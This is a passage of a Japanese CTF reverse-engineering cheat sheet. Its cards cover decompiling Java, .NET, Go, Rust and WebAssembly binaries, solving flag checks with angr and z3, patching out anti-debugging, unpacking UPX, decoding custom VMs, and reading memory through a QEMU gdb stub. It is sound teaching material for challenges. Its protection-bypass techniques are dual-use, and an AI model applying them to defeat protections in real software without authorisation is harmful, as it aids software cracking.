- コードの要点: `java -jar cfr.jar chall.jar --outputdir out` / `jadx -d out app.apk`
- 落とし穴: 難読化（ProGuard）で名前が a, b, c になっていても、文字列と定数から判定のメソッドを探す。Java の char は 16bit、byte は符号付きで、`& 0xff` が要る。
- 出典: WaniCTF 2023 javersing https://github.com/wani-hackase/wanictf2023-writeup/tree/main/rev/javersing / LA CTF 2024 the-secret-of-java-island https://github.com/uclaacm/lactf-archive/tree/main/2024/rev/the-secret-of-java-island

### [Rev] .NET（C#）・Unity のデコンパイル
- 見分け方: `file` で `PE32 ... Mono/.Net assembly` と出る。Unity のゲームなら `*_Data/Managed/Assembly-CSharp.dll` がある。
- 解法: ILSpy（ilspycmd）、dnSpyEx、dotPeek でデコンパイルし、判定するメソッドを読む。Unity では Assembly-CSharp.dll を開き、スコアやクリア条件の処理を探す。IL2CPP のビルド（GameAssembly.dll と global-metadata.dat）なら Il2CppDumper を使う。
- コードの要点: `ilspycmd -p -o out chall.exe`（Linux コンテナでも動く）
- 落とし穴: dnSpy はデバッガとして使うと便利だが Windows 専用。コンテナでは ilspycmd で読むだけにする。ConfuserEx などの難読化は de4dot で戻す。
- 出典: ctf-wiki や各大会の初級 Rev（例: picoCTF の .NET 問題）。方法は ILSpy の README https://github.com/icsharpcode/ILSpy を参照

### [Rev] angr で入力を求める（find / avoid）
- 見分け方: 分岐が多い判定で、手で読むのは面倒だが、入力が短い固定長で、成功と失敗のメッセージがはっきりしている。
- 解法: 成功を表示するブロックのアドレスを find、失敗を avoid にして探索する。入力は stdin のシンボル変数にし、printable の制約を付ける。
- コードの要点:
  ```python
  p = angr.Project('./chall', auto_load_libs=False); flag = claripy.BVS('f', 8*32)
  s = p.factory.full_init_state(stdin=flag); sm = p.factory.simulation_manager(s)
  sm.explore(find=lambda s: b'Correct' in s.posix.dumps(1), avoid=lambda s: b'Wrong' in s.posix.dumps(1))
  print(sm.found[0].posix.dumps(0))
  ```
- 落とし穴: PIE のバイナリでは、angr がベースを 0x400000 に置くので、Ghidra のアドレス（0x100000 起点）を直す。ハッシュや大きいループ、ファイル I/O で状態が爆発するので、判定関数だけを `call_state` で解くか z3 に切り替える。angr は静的に記号実行するので、ptrace のない QEMU 環境でも動く。
- 出典: DarkCTF 2020 jack（PIE のベースの注意） https://ctftime.org/writeup/23810 / UIUCTF 2020 cricket32 https://ctftime.org/writeup/22420 / angr_ctf https://github.com/giladreich/angr_ctf

### [Rev] z3 で連立の制約を解く
- 見分け方: `f[0]+f[3]*2 == 0x1a3 && f[1]^f[5] == ...` のような条件が数十個並ぶ。文字同士が絡むので 1 文字ずつ逆算できない。
- 解法: デコンパイル結果をほぼそのまま z3 の式に写す。BitVec(8) で 1 文字ずつ変数を作り、printable と flag 形式の制約を足す。
- コードの要点:
  ```python
  from z3 import *; f = [BitVec(f'f{i}', 8) for i in range(n)]; s = Solver()
  s.add(f[0] + f[3]*2 == 0x1a3); [s.add(c >= 0x20, c < 0x7f) for c in f]
  if s.check() == sat: print(bytes(s.model()[c].as_long() for c in f))
  ```
- 落とし穴: C では int に昇格して計算するので、桁あふれがある式は BitVec(32) で ZeroExt/SignExt してから計算する。`>>` は z3 では算術シフトなので、unsigned なら LShR を使う。解が複数あれば、得た解を否定する制約を足して列挙する。
- 出典: ImaginaryCTF 2023 Reversing（typechecker / snailchecker など制約型） https://github.com/ImaginaryCTF/ImaginaryCTF-2023-Challenges

### [Rev] アンチデバッグ（ptrace・タイミング・IsDebuggerPresent）を無効にする
- 見分け方: `ptrace(PTRACE_TRACEME)` の戻り値で分岐する。`/proc/self/status` の TracerPid を読む。rdtsc や clock_gettime の差で判定する。Windows なら IsDebuggerPresent や NtQueryInformationProcess。
- 解法: 判定の分岐を NOP や jmp にパッチする（Ghidra の Patch Instruction、または `printf '\x90...' | dd conv=notrunc`）。動的解析しなくても読めることが多いので、まず静的に判定の後の処理を読む。
- コードの要点: `elf = ELF('./chall'); elf.asm(addr, 'xor eax, eax'); elf.save('./patched')`
- 落とし穴: QEMU の gdb stub は ptrace を使わないので、PTRACE_TRACEME のチェックには引っかからないことがある（qemu-user 上では ptrace が未実装で -1 が返り、逆に「デバッガあり」と判定されることもある）。ptrace の戻り値を鍵の計算に使う問題もあるので、NOP にした後の値を確かめる。
- 出典: ctf-wiki 反调试 https://ctf-wiki.org/reverse/linux/ （Linux のアンチデバッグの章）

### [Rev] Go のバイナリを読む
- 見分け方: strings に `runtime.`、`go1.2x`、`Go build ID` が出る。サイズが数 MB ある。
- 解法: main パッケージの関数（`main.main`、`main.check`）から読む。stripped でも pclntab に関数名が残るので、GoReSym や Ghidra 11 以降の Go 対応、IDA の golang 対応で名前を戻す。
- コードの要点: `GoReSym -t -p chall > syms.json`（関数名とアドレス）
- 落とし穴: Go の文字列は NUL で終わらず「ポインタ + 長さ」なので、strings で隣の文字列とつながって見える。Go 1.17 以降はレジスタで引数を渡す（rax, rbx, rcx, ...）ので、Ghidra の引数の推定がずれる。スライスは（ptr, len, cap）の 3 つ組。
- 出典: picoCTF 2021 gogo（Go の判定関数を読む） https://play.picoctf.org/practice （picoGym の問題一覧） / GoReSym https://github.com/mandiant/GoReSym

### [Rev] Rust のバイナリを読む
- 見分け方: strings に `rustc`、`/rustc/<hash>/library/`、`panicked at` が出る。関数名が `_ZN...17h<hash>E` の形。
- 解法: `main` から `std::rt::lang_start` に渡される関数ポインタ（`<crate>::main`）を探して読む。panic のメッセージに含まれるソースのパスと行番号で、判定の位置が分かる。
- コードの要点: `rustfilt` や `c++filt` 相当で名前を戻す（Ghidra は demangle できる）。`nm -C chall | grep ::main`
- 落とし穴: 境界検査と panic の分岐が多く、処理の本体が埋もれる。`core::panicking` に行く分岐は読み飛ばす。iterator の chain（map / zip / fold）はインライン化されて 1 つのループになるので、ループの中の演算だけを抜き出す。
- 出典: DownUnderCTF 2024 rusty-vault https://github.com/DownUnderCTF/Challenges_2024_Public/tree/main/rev/rusty-vault

### [Rev] WebAssembly（.wasm）
- 見分け方: Web ページで `.wasm` を読み込む、または先頭が `\0asm`。
- 解法: `wasm2wat` でテキストにし、export された判定関数を読む。長ければ `wasm-decompile`（擬似コード）、Ghidra の wasm プラグイン、または wasm2c で C にしてから gcc -O で読む。動的に確かめるなら node で `WebAssembly.instantiate` して関数を直接呼ぶ。
- コードの要点:
  ```js
  const {instance} = await WebAssembly.instantiate(fs.readFileSync('c.wasm'), imports);
  new Uint8Array(instance.exports.memory.buffer, off, len)  // 比較対象の定数をメモリから読む
  ```
- 落とし穴: 定数はデータセグメント（`(data ...)`）にあるので、メモリのオフセットとして読む。imports（env.xxx）を用意しないと instantiate できないので、空の関数で埋める。
- 出典: WaniCTF 2023 web_assembly https://github.com/wani-hackase/wanictf2023-writeup/tree/main/rev/web_assembly / BRICS CTF 2023 flagcmp（Ghidra の wasm プラグイン） https://github.com/blueset/sekai.team/blob/master/data/blog/bricsctf-quals-2023/flagcmp.md

### [Rev] UPX などでパックされている
- 見分け方: strings に `UPX!`、`$Info: This file is packed with the UPX`。セクション名が UPX0 / UPX1。インポートがほとんどない。
- 解法: `upx -d chall -o unpacked` で戻してから読む。マジックを書き換えて upx -d が失敗するようにしてあれば、`UPX!` の文字列を戻してから試す。
- コードの要点: `sed -i 's/XXX!/UPX!/g'` 相当をバイナリで行う（python で `data.replace(b'XXX!', b'UPX!')`）。
- 落とし穴: 独自のパッカーなら、展開後に元のエントリポイントへ jmp する箇所で、QEMU の gdb stub を使ってメモリをダンプする（`dump memory out.bin start end`）。
- 出典: picoCTF 2022 unpackme（UPX） https://play.picoctf.org/practice

### [Rev] 独自の VM（バイトコードのインタプリタ）
- 見分け方: 大きな switch（jump table）を回すループがあり、配列の命令列を 1 つずつ読んで処理する。問題名に vm が付くことが多い。
- 解法: opcode ごとの処理を表にし、命令列を Python で逆アセンブルする小さいスクリプトを書く。逆アセンブルした結果は多くの場合、単純な XOR や加算の比較なので、前のカードの手順で逆算するか z3 に渡す。
- コードの要点: `ops = {0x01: ('push', 1), 0x02: ('xor', 0), ...}; pc = 0; while pc < len(code): op, n = ops[code[pc]]; print(pc, op, code[pc+1:pc+1+n]); pc += 1+n`
- 落とし穴: 命令の長さが opcode ごとに違う。分岐命令があると直線的に読めないので、トレースを出す（Python でエミュレートして、比較命令のたびに状態を表示する）。
- 出典: ImaginaryCTF 2023 vmcastle https://github.com/ImaginaryCTF/ImaginaryCTF-2023-Challenges

### [Rev] 比較直前でメモリを読む（QEMU の gdb stub で動的に）
- 見分け方: 判定の前の変換が複雑で読み切れないが、最後は memcmp や「期待値の配列との比較」になる。
- 解法: `qemu-x86_64 -g 1234 ./chall` で起動し、比較する命令に breakpoint を置いて、期待値（変換後の正解）と自分の入力を変換した値を読む。変換が 1 文字ずつなら、入力を 1 文字変えるたびに比較を通る長さで判定して 1 文字ずつ決める。
- コードの要点: gdb で `b *0x401234` → `c` → `x/32bx $rsi`。PIE なら qemu-user のベース（多くの場合 0x4000000000 前後、`info proc mappings` で確かめる）に足す。
- 落とし穴: qemu-user の gdb stub はスレッドや fork の追跡が弱い。ハードウェアの watchpoint は使えないことがあるので、breakpoint で代わりにする。
- 出典: qemu の gdb stub のドキュメント https://www.qemu.org/docs/master/user/main.html
